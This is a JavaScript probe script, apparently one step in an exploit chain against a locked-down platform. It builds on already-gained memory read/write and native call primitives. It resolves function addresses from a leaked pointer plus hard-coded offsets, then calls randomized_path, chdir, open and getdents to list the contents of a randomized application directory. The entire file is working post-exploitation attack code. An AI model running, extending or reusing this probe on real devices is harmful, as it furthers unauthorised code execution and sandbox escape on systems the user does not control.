// probe172 — list <app>/common and <app>/common_ex.
//
// probe171 resolved the randomized app dir via randomized_path (proc->path)
// and showed it contains only "common" and "common_ex".  The name changes per
// boot, so chdir to the runtime name and then open the constant relative
// paths.  getdents dumps both listings.
const P172_PATHLEN = 0x100;
const P172_BUF = 0x800;

function poc_run() {
  const t = native_context.targets;
  const b = Number(t.errno_fn) - OFFSETS.lk_errno;
  const S = (rva) => b + rva;

  const RAND_PATH = S(0x1c200); // 602
  const CHDIR = S(0x1cbc0);     // 12
  const OPEN = S(0x1bed0);      // 5
  const GETDENTS = S(0x1d550);  // 272

  const m = (n) => {
    const p = malloc(n);
    for (let i = 0; i < n; i++) write8(p + i, 0);
    return p;
  };
  const str = (s) => {
    const p = m(s.length + 1);
    for (let i = 0; i < s.length; i++) write8(p + i, s.charCodeAt(i));
    return p;
  };
  const pbuf = m(P172_PATHLEN);
  const lenp = m(8);
  write64(lenp, P172_PATHLEN);
  const common = str('common');
  const commonEx = str('common_ex');
  const bufA = m(P172_BUF);
  const bufB = m(P172_BUF);

  const calls = [];
  calls.push({ address: RAND_PATH, args: [0, pbuf, lenp], tag: 'rpath' });
  calls.push({ address: CHDIR, args: [pbuf], tag: 'chdir' });
  calls.push({ address: OPEN, args: [common, 0x20000, 0], tag: 'openA' });
  calls.push({ address: GETDENTS, args: [5, bufA, P172_BUF], tag: 'gdA' });
  calls.push({ address: OPEN, args: [commonEx, 0x20000, 0], tag: 'openB' });
  calls.push({ address: GETDENTS, args: [6, bufB, P172_BUF], tag: 'gdB' });
  calls.push({ address: b + OFFSETS.lk_errno, args: [], tag: 'errno' });

  const outputs = [];
  for (let off = 0; off < 0x100; off += 0x40)
    outputs.push({ tag: 'A' + off.toString(16), addr: bufA + off, length: 64 });
  for (let off = 0; off < 0x100; off += 0x40)
    outputs.push({ tag: 'B' + off.toString(16), addr: bufB + off, length: 64 });
  globalThis.PROBE_OUTPUTS = outputs;
  return calls;
}
